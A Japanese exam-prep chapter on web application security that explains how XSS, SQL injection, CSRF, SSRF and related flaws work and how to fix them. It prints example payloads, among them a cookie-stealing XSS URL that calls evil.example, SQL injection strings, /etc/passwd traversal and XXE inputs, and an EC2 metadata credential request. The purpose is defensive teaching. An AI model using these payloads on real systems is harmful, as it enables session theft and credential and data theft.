# Web アプリケーションセキュリティ

<span class="tag-sc">SC</span> <span class="tag-aws">AWS（WAF）</span>

支援士の科目B では、Web アプリケーションの脆弱性が**ほぼ毎回**出題されます。しかも「XSS とは何か」ではなく、**ソースコードやログ、HTTP リクエストを読んで、どこが脆弱で、攻撃者が何を入力し、どう直すか**が問われます。この章では、攻撃が成立する仕組みを、コードとリクエストのレベルで説明します。

## 前提：同一オリジンポリシー（SOP）

Web セキュリティのほとんどの話は、ブラウザの**同一オリジンポリシー**を軸にしています。

**オリジン** = **スキーム + ホスト + ポート**

| URL | `https://example.com` と同一オリジン？ |
|---|---|
| `https://example.com/app` | ✅（パスは関係ない） |
| `http://example.com` | ❌ スキームが違う |
| `https://api.example.com` | ❌ ホストが違う |
| `https://example.com:8443` | ❌ ポートが違う |

SOP は、**あるオリジンのスクリプトが、別のオリジンのデータを読むこと**を制限します。ただし、**別のオリジンへのリクエストを送ること自体は、多くの場合で制限されません**（フォームの送信、`<img>` の読み込みなど）。この「送れるけど読めない」という性質が、CSRF が成立する理由です。

!!! tip "サイト（Site）とオリジン（Origin）の違い"
    **サイト** = スキーム + 登録可能ドメイン（eTLD+1）です。`https://a.example.com` と `https://b.example.com` は**別オリジンですが、同じサイト**です。Cookie の `SameSite` 属性は「サイト」で判定します。

## OWASP Top 10

OWASP Top 10 は、Web アプリケーションの重大なリスクのランキングです。2021年版の次の版として、**2025年版**が公開されています。

| 2021年版 | 2025年版（主な変化） |
|---|---|
| A01 アクセス制御の不備 | A01 アクセス制御の不備（引き続き1位。**SSRF が統合**された） |
| A02 暗号化の失敗 | A02 **セキュリティ設定のミス**（順位が上昇） |
| A03 インジェクション | A03 **ソフトウェアサプライチェーンの失敗**（新設。旧「脆弱で古いコンポーネント」を拡張） |
| A04 安全でない設計 | A04 暗号化の失敗 |
| A05 セキュリティ設定のミス | A05 インジェクション |
| A06 脆弱で古いコンポーネント | A06 安全でない設計 |
| A07 識別と認証の失敗 | A07 認証の失敗 |
| A08 ソフトウェアとデータの整合性の不具合 | A08 ソフトウェアとデータの整合性の不具合 |
| A09 セキュリティログとモニタリングの失敗 | A09 ログとアラートの失敗 |
| A10 SSRF | A10 **例外的な状況の不適切な処理**（新設） |

順位の細かい変化よりも、「**アクセス制御の不備がずっと1位**」「**サプライチェーンが独立した項目になった**」という流れを押さえてください。最新の内容は [OWASP Top 10 公式サイト](https://owasp.org/Top10/) で確認しましょう。

## クロスサイトスクリプティング（XSS）

攻撃者が用意したスクリプトを、**脆弱なサイトのオリジンで**被害者のブラウザに実行させる攻撃です。そのサイトのオリジンで動くので、SOP の保護が効きません。

### 3つの種類

```mermaid
flowchart TB
    subgraph R["反射型（Reflected）"]
        direction LR
        R1[攻撃者が罠のURLを送る] --> R2[被害者がクリック] --> R3[サーバーが入力を<br/>そのままHTMLに出力] --> R4[スクリプト実行]
    end
    subgraph S["格納型（Stored）"]
        direction LR
        S1[攻撃者が掲示板に<br/>スクリプトを投稿] --> S2[(DBに保存)] --> S3[閲覧した全員の<br/>ブラウザで実行]
    end
    subgraph D["DOM-based"]
        direction LR
        D1[URLのフラグメントなど] --> D2[クライアント側JSが<br/>innerHTML等に書き込む] --> D3[スクリプト実行<br/>※サーバーを経由しない場合も]
    end
```

### 脆弱なコードと攻撃

```html
<!-- 検索結果ページ（脆弱） -->
<p>「<?php echo $_GET['q']; ?>」の検索結果</p>
```

攻撃者が被害者に踏ませる URL：

```
https://shop.example/search?q=<script>fetch('https://evil.example/?c='+document.cookie)</script>
```

被害者のブラウザでは `shop.example` のオリジンでスクリプトが動き、Cookie が攻撃者に送られます。

### XSS で何ができるか

- **セッション Cookie の窃取**（`HttpOnly` がない場合）
- そのサイト上での**任意の操作**（Cookie を盗まなくても、被害者の権限で API を呼べる）。**HttpOnly だけでは XSS の被害は防げません**。
- 偽のログインフォームを表示してパスワードを盗む
- キーロガーの設置、画面の改ざん

### 対策：出力する場所（コンテキスト）に合わせたエスケープ

XSS 対策の本質は、**データがコードとして解釈されないように、出力する場所の文法に合わせてエスケープすること**です。入力時の検証は補助的な対策です。

| 出力するコンテキスト | 必要な処理 | 例 |
|---|---|---|
| HTML の要素の内容 | `<` `>` `&` `"` `'` を実体参照に | `&lt;script&gt;` |
| HTML の属性値 | 属性値を `"` で囲み、上記をエスケープ | `<input value="&quot;...">` |
| URL（href, src） | **スキームを `http:` / `https:` に限定**（`javascript:` を拒否）＋ URL エンコード | `<a href="javascript:alert(1)">` は、エスケープしても防げない |
| JavaScript の文字列 | JS の文字列としてエスケープ（`\x3c` など）。**できればデータ属性や JSON を経由する** | |
| CSS | 原則としてユーザー入力を入れない | |

```javascript
// DOM-based XSS（脆弱）
document.getElementById('msg').innerHTML = location.hash.slice(1);

// 安全：テキストとして扱う
document.getElementById('msg').textContent = location.hash.slice(1);
```

**多層的な対策**：

- **テンプレートエンジンの自動エスケープ**を使う（React の JSX、Thymeleaf の `th:text` など）。`dangerouslySetInnerHTML` や `th:utext` は要注意です。
- **Cookie の HttpOnly 属性**：JavaScript から Cookie を読めなくします（被害の軽減）。
- **CSP**（後述）：スクリプトの実行を制限します。
- **Trusted Types**：DOM-based XSS の危険な API（innerHTML など）に、文字列を直接渡せないようにします。

## SQL インジェクション

### 仕組み

```java
// 脆弱：文字列連結でSQLを組み立てる
String sql = "SELECT * FROM users WHERE id = '" + id + "' AND password = '" + pw + "'";
```

`id` に `admin' --` を入力すると：

```sql
SELECT * FROM users WHERE id = 'admin' --' AND password = '...'
```

`--` 以降はコメントになり、パスワードの確認なしで admin としてログインできます。

| 手法 | 内容 |
|---|---|
| **UNION ベース** | `' UNION SELECT username, password FROM users --` で、別のテーブルの内容を結果に混ぜる |
| **エラーベース** | エラーメッセージに DB の情報を出させる |
| **ブラインド（真偽値）** | `' AND SUBSTRING(password,1,1)='a' --` の結果（ページの違い）から1文字ずつ推測する |
| **ブラインド（時間差）** | `' AND IF(条件, SLEEP(5), 0) --` の応答時間の違いから推測する |
| **セカンドオーダー** | 一度 DB に保存された値が、後で別の SQL に連結されたときに発火する |

### 対策：プレースホルダ（バインド変数）

```java
// 安全：プリペアドステートメント
PreparedStatement ps = conn.prepareStatement(
    "SELECT * FROM users WHERE id = ? AND password_hash = ?");
ps.setString(1, id);
ps.setString(2, hash);
```

**なぜ安全なのか**：SQL の**構文の解析（パース）が、値を入れる前に終わっている**からです。後から入る値は、どんな内容でも「値」としてしか扱われず、SQL の構文を変えられません。

!!! warning "プレースホルダが使えない場所"
    テーブル名、列名、`ORDER BY` の並び順（`ASC` / `DESC`）にはプレースホルダが使えません。こういう場所にユーザー入力を使う場合は、**許可リスト**（あらかじめ決めた値のどれかに一致するか）で検証します。

**補助的な対策**：DB アカウントの最小権限（Web アプリ用のアカウントに DROP の権限を与えない）、エラーメッセージを画面に出さない、WAF。

### その他のインジェクション

| 種類 | 原因 | 対策 |
|---|---|---|
| **OS コマンドインジェクション** | シェルを経由して外部コマンドを実行する（`system()`、`Runtime.exec("sh -c ...")`） | シェルを経由しない API を使う。引数を配列で渡す |
| **パストラバーサル** | `../../etc/passwd` のように、ファイルパスの入力で上位のディレクトリをたどる | ファイル名を直接受け取らない（ID で指定させる）。`basename` で正規化 |
| **XXE**（XML 外部実体参照） | XML パーサが外部実体（`<!ENTITY x SYSTEM "file:///etc/passwd">`）を解決してしまう | パーサの設定で外部実体や DTD を無効にする |
| **LDAP インジェクション** | LDAP のフィルタに入力を連結する | 特殊文字のエスケープ |
| **HTTP ヘッダーインジェクション** | ヘッダーの値に改行（CRLF）を入れて、ヘッダーを追加したり本文を差し込んだりする | ヘッダーの値の改行を拒否する（今のフレームワークはたいてい拒否する） |
| **テンプレートインジェクション（SSTI）** | ユーザー入力をテンプレートとして評価してしまう | テンプレートとデータを分ける |
| **プロンプトインジェクション** | LLM への指示とデータの区別がない | [生成 AI のセキュリティ](../aws/genai.md) |

## クロスサイトリクエストフォージェリ（CSRF）

### 仕組み

```mermaid
sequenceDiagram
    participant V as 被害者のブラウザ
    participant B as bank.example（ログイン済み）
    participant E as evil.example（罠サイト）
    V->>B: ログイン（セッションCookieを受け取る）
    V->>E: 罠サイトを閲覧
    E->>V: 自動送信されるフォーム<br/>action="https://bank.example/transfer"<br/>to=attacker, amount=1000000
    V->>B: POST /transfer（Cookieが自動で付く!）
    B->>B: 正規のセッションなので処理してしまう
    Note over E: 攻撃者は応答を読めない（SOP）が、<br/>「送金」という副作用は起きる
```

**成立の条件**：(1) 被害者がログインしている、(2) 処理が Cookie だけでセッションを識別している、(3) リクエストのパラメータを攻撃者が予測できる。

### 対策

| 対策 | 仕組み | 注意点 |
|---|---|---|
| **CSRF トークン** | セッションに紐づく、**推測できない**トークンをフォームに埋め込み、送信時に照合する | 罠サイトは SOP のせいで、正規のページからトークンを読めない |
| **SameSite 属性** | 別サイトからのリクエストに Cookie を付けない | `Lax` は、トップレベルの GET 遷移では Cookie を送る。GET で状態を変える設計だと防げない |
| **重要な操作での再認証** | パスワードの再入力 | 攻撃者は被害者のパスワードを知らない |
| Origin / Referer ヘッダーの確認 | 送信元のオリジンを確認する | ヘッダーが付かない場合の扱いに注意 |
| カスタムヘッダーの必須化 | `X-Requested-With` など | 別オリジンからカスタムヘッダーを付けるには CORS のプリフライトが必要になる |

!!! tip "CSRF と XSS の違いを一言で"
    **XSS**：攻撃者のスクリプトが**サイトの中で動く**（何でもできる）。
    **CSRF**：攻撃者は**サイトの外からリクエストを送らせるだけ**（応答は読めない）。
    **XSS があると CSRF トークンは無意味になります**。サイトの中で動くスクリプトは、トークンを読めるからです。

## セッション管理

### Cookie の属性

```
Set-Cookie: SESSIONID=8f3a...; Secure; HttpOnly; SameSite=Lax; Path=/; Max-Age=3600
```

| 属性 | 効果 | 防ぐもの |
|---|---|---|
| **Secure** | HTTPS の通信でだけ送る | 盗聴 |
| **HttpOnly** | JavaScript から読めない | XSS による Cookie の窃取（**XSS そのものではない**） |
| **SameSite=Strict** | 別サイトからのリクエストには一切送らない | CSRF（ただし、外部のリンクから来たときにログインしていない状態になる） |
| **SameSite=Lax** | 別サイトからは、トップレベルの GET 遷移だけ送る（今のブラウザの既定値） | CSRF の多く |
| **SameSite=None** | 常に送る。**Secure が必須** | |
| **Domain** | 指定すると**サブドメインにも送られる** | 指定しないのが最も安全 |
| `__Host-` 接頭辞 | Secure 必須、Domain 指定禁止、Path=/ を強制 | サブドメインからの Cookie の上書き |

### セッションへの攻撃

| 攻撃 | 内容 | 対策 |
|---|---|---|
| セッション ID の推測 | 連番や時刻から推測する | CSPRNG で十分な長さの ID を作る |
| セッション ID の窃取 | XSS、盗聴、URL に埋め込まれた ID のリファラ漏れ | HttpOnly、Secure、URL に ID を入れない |
| **セッション固定攻撃** | 攻撃者が自分で取得したセッション ID を被害者に使わせ、被害者がログインした後にその ID で乗っ取る | **ログインの成功時にセッション ID を再発行する** |

## アクセス制御の不備（認可の欠陥）

OWASP Top 10 で1位の項目です。**WAF では防げない**ことが多い、アプリケーションのロジックの問題です。

| 種類 | 例 |
|---|---|
| **IDOR**（安全でない直接オブジェクト参照） | `GET /api/orders/1001` の ID を `1002` に変えると、他人の注文が見える |
| 機能レベルのアクセス制御の欠如 | 一般ユーザーが `/admin/deleteUser` を直接呼べる |
| 権限昇格（Mass Assignment） | ユーザー情報の更新 API に `"role":"admin"` を追加すると通ってしまう |
| クライアント側だけでの制御 | ボタンを非表示にしているだけで、API 側でチェックしていない |

**対策**：すべてのリクエストで、**サーバー側で**「この利用者は、このリソースに対して、この操作をしてよいか」を確認します。推測しにくい ID（UUID）にするのは補助策にすぎず、それだけでは対策になりません。

## SSRF（サーバーサイドリクエストフォージェリ）

サーバーに、**攻撃者が指定した URL へリクエストを送らせる**攻撃です。サーバーは内部ネットワークにいるので、外部から直接は届かない場所にアクセスできてしまいます。

```mermaid
sequenceDiagram
    participant A as 攻撃者
    participant W as Webアプリ（EC2）<br/>「URLから画像を取り込む」機能
    participant M as インスタンスメタデータ<br/>169.254.169.254
    A->>W: url=http://169.254.169.254/latest/meta-data/iam/security-credentials/my-role
    W->>M: GET（サーバー内部から）
    M->>W: 一時的な認証情報（AccessKeyId, SecretAccessKey, Token）
    W->>A: 取得結果をそのまま表示
    Note over A: 盗んだ認証情報で、AWSのAPIを<br/>EC2のロールの権限で呼べる
```

!!! danger "Capital One 事件（2019年）"
    WAF の設定ミスによる SSRF で、EC2 のインスタンスメタデータから IAM ロールの認証情報が盗まれ、S3 から約1億人分の個人情報が流出しました。この事件をきっかけに、AWS は **IMDSv2** を導入しました。

**IMDSv2** は、まず `PUT` リクエストでセッショントークンを取得し、そのトークンをヘッダーに付けないとメタデータを返しません。

- 多くの SSRF の脆弱性は、`GET` しか送れず、カスタムヘッダーも付けられないので、IMDSv2 で防げます。
- `PUT` の応答の **IP の TTL（ホップ数）が既定で 1** なので、コンテナやプロキシを経由した転送で届かなくなります。
- `X-Forwarded-For` ヘッダーが付いたリクエストは拒否されます（リバースプロキシ経由の悪用への対策）。

**対策**：

- **許可リスト**で、接続先のドメインやスキームを制限する（拒否リストはバイパスされやすい：`http://0x7f000001/`、`http://[::ffff:127.0.0.1]/`、DNS リバインディングなど）
- 名前解決した後の IP アドレスが、内部の範囲でないかを確認する
- **IMDSv2 を必須にする**（AWS）、ロールの権限を最小にする
- アウトバウンドの通信を、ネットワークの層でも制限する

## CORS（オリジン間リソース共有）

SOP の制限を、**サーバー側の宣言によって緩める**仕組みです。CORS は「セキュリティを強化する」仕組みではなく、「**安全に緩める**」仕組みです。

```mermaid
sequenceDiagram
    participant B as ブラウザ（app.example のページ）
    participant A as api.example
    B->>A: OPTIONS /data（プリフライト）<br/>Origin: https://app.example<br/>Access-Control-Request-Method: PUT
    A->>B: Access-Control-Allow-Origin: https://app.example<br/>Access-Control-Allow-Methods: GET, PUT<br/>Access-Control-Allow-Credentials: true
    B->>A: PUT /data（本番のリクエスト、Cookie付き）
    A->>B: レスポンス + Access-Control-Allow-Origin
    Note over B: ヘッダーが一致すれば、JSが応答を読める
```

!!! warning "危険な CORS の設定"
    - リクエストの `Origin` ヘッダーを、そのまま `Access-Control-Allow-Origin` に反映し、さらに `Access-Control-Allow-Credentials: true` を返す → **どのサイトからでも、ログイン中の利用者のデータを読めてしまいます**。
    - `Origin: null` を許可する（サンドボックス化された iframe などから送れる）。
    - オリジンのチェックを前方一致や部分一致で行う（`https://example.com.evil.example` が通ってしまう）。

## CSP（コンテンツセキュリティポリシー）

ブラウザに、「このページで読み込んでよいリソースの出どころ」を指示するレスポンスヘッダーです。XSS の**被害を軽減する**多層防御の1つです。

```
Content-Security-Policy:
  default-src 'self';
  script-src 'nonce-r4nd0m' 'strict-dynamic';
  object-src 'none';
  base-uri 'none';
  frame-ancestors 'none';
  report-to csp-endpoint
```

- `script-src 'nonce-...'`：サーバーがリクエストごとに生成した nonce を持つ `<script>` だけを実行します。攻撃者は nonce を知らないので、注入したスクリプトは動きません。
- `'unsafe-inline'` を許可すると、XSS 対策としての効果がほぼなくなります。
- `frame-ancestors`：このページを iframe に埋め込んでよいサイトを指定します（**クリックジャッキング**対策。古い `X-Frame-Options` の後継）。
- まず `Content-Security-Policy-Report-Only` で違反の報告だけを集め、問題がないことを確認してから適用するのが定石です。

## その他の重要な脆弱性

| 脆弱性 | 概要 | 対策 |
|---|---|---|
| **クリックジャッキング** | 透明な iframe で正規のサイトを重ね、利用者に意図しないクリックをさせる | `frame-ancestors`、`X-Frame-Options: DENY` |
| **オープンリダイレクト** | `?next=https://evil.example` で、任意のサイトへリダイレクトさせる。フィッシングや OAuth の悪用に使われる | リダイレクト先を許可リストで制限する |
| **安全でないデシリアライゼーション** | 信頼できないデータをデシリアライズして、任意のコードが実行される（Java の `ObjectInputStream` など） | 信頼できないデータをデシリアライズしない。JSON などの単純な形式を使う |
| **ファイルアップロード** | Web シェル（`.php` や `.jsp`）をアップロードして実行する | 拡張子の許可リスト、公開ディレクトリの外に保存する、ファイル名を付け直す、別のドメインから配信する |
| **レースコンディション** | 残高の確認と引き落としの間に、同時にリクエストを送る（TOCTOU） | トランザクション、排他制御、冪等キー |
| **HTTP リクエストスマグリング** | フロントとバックエンドで、リクエストの境界（`Content-Length` と `Transfer-Encoding`）の解釈がずれることを突く | プロキシとサーバーで解釈を統一する、HTTP/2 をエンドツーエンドで使う |
| **Web キャッシュポイズニング** | キャッシュのキーに含まれないヘッダーで応答を変化させ、有害な応答をキャッシュさせる | キャッシュのキーの設計、キーに含まれない入力を応答に反映しない |

## WAF の役割と限界

**WAF**（Web Application Firewall）は、HTTP リクエストを検査して、攻撃のパターンを遮断します。

- 向いていること：既知の攻撃パターン（SQLi、XSS の典型的なもの）、**脆弱性が見つかってから修正するまでの暫定対策（仮想パッチ）**、レート制限、ボット対策、地域による制限
- 向いていないこと：**認可の欠陥（IDOR）**、ビジネスロジックの欠陥、正規の通信と見分けがつかない攻撃

!!! example "AWS WAF"
    - **マネージドルールグループ**：AWS や販売者が管理するルール。`AWSManagedRulesCommonRuleSet`（OWASP の一般的な脅威）、`SQLiRuleSet`、`KnownBadInputsRuleSet`（Log4Shell など）、`AmazonIpReputationList`、**Bot Control**、**Account Takeover Prevention（ATP）** など。
    - **レートベースのルール**：一定時間内のリクエスト数で遮断します。
    - 新しいルールは、まず **Count モード**で様子を見てから Block に切り替えます。IPS の導入手順と同じ考え方です。
    - CloudFront、ALB、API Gateway、AppSync、Cognito ユーザープール、App Runner、Verified Access に関連付けられます。

## 理解度チェック

??? question "Q1. 入力値の `<` と `>` を削除する処理を入れたので、XSS 対策は完了した。正しい？"
    不十分です。(1) 属性値の中では、`"` で属性を抜け出して `onmouseover=alert(1)` のようなイベントハンドラを入れられます。(2) `href` 属性には `javascript:alert(1)` を入れられます。(3) JavaScript の文字列の中では、`'` で抜け出せます。出力する場所に合わせたエスケープが必要です。

??? question "Q2. CSRF 対策として、トークンを Cookie にも入れて、フォームの値と一致するかを確認している（Double Submit Cookie）。この方式の弱点は？"
    攻撃者がサブドメインを支配している場合や、Cookie を書き込める脆弱性（ヘッダーインジェクションなど）がある場合、攻撃者は Cookie の値を自由に設定でき、フォームの値と一致させられます。トークンをセッションと暗号的に結びつける（HMAC で署名する）、`__Host-` 接頭辞の Cookie を使う、などで強化します。

??? question "Q3. 「URL を指定すると OGP 画像を取得する」機能がある。どんな脆弱性に注意し、どう設計する？"
    **SSRF** に注意します。接続先を http/https に限定し、名前解決した後の IP アドレスがプライベート範囲、ループバック、リンクローカル（169.254.0.0/16）でないかを確認します。DNS リバインディングに備えて、確認した IP アドレスに対して接続します。リダイレクトを追う場合は、リダイレクト先でも同じ確認をします。さらに、取得処理を内部ネットワークから隔離された環境で動かし、AWS なら IMDSv2 を必須にします。

## 参考文献・リンク

- 書籍：『**体系的に学ぶ 安全なWebアプリケーションの作り方 第2版**』（徳丸浩、SB クリエイティブ）：通称「徳丸本」。**SC 受験者には必読**です。脆弱性の原理と対策が、日本語で最も体系的に書かれています。
- 書籍：『Webブラウザセキュリティ』（米内貴志、ラムダノート）：SOP、CORS、CSP など、ブラウザ側の仕組みを深く理解できます。
- 書籍：『ハッキング・ラボのつくりかた 完全版』（IPUSIRON、翔泳社）：自分で検証環境を作って学ぶための本です。
- [IPA 安全なウェブサイトの作り方](https://www.ipa.go.jp/security/vuln/websecurity/about.html)：**SC の出題の背景になっている資料**です。無料で読めます。
- [OWASP Top 10](https://owasp.org/Top10/)
- [OWASP Cheat Sheet Series](https://cheatsheetseries.owasp.org/)：脆弱性ごとの具体的な対策集です。XSS、SQLi、CSRF、SSRF などすべて揃っています。
- [OWASP ASVS（Application Security Verification Standard）](https://owasp.org/www-project-application-security-verification-standard/)：セキュリティ要件のチェックリストです。
- [PortSwigger Web Security Academy](https://portswigger.net/web-security)：**無料で、最高品質のハンズオン教材**です。脆弱性ごとに解説と演習（ラボ）があり、ブラウザだけで実際に攻撃できます。強くおすすめします。
- [MDN Web Docs: Web セキュリティ](https://developer.mozilla.org/ja/docs/Web/Security)：SOP、CORS、CSP、Cookie の仕様の確認に。
- [徳丸浩の日記](https://blog.tokumaru.org/) / [徳丸浩のウェブセキュリティ講座（YouTube）](https://www.youtube.com/@ockeghem)：脆弱性の解説や、実際の事件の分析。
- [AWS ブログ：Add defense in depth against open firewalls, reverse proxies, and SSRF vulnerabilities with enhancements to the EC2 Instance Metadata Service](https://aws.amazon.com/blogs/security/defense-in-depth-open-firewalls-reverse-proxies-ssrf-vulnerabilities-ec2-instance-metadata-service/)：IMDSv2 の設計意図を説明した記事です。
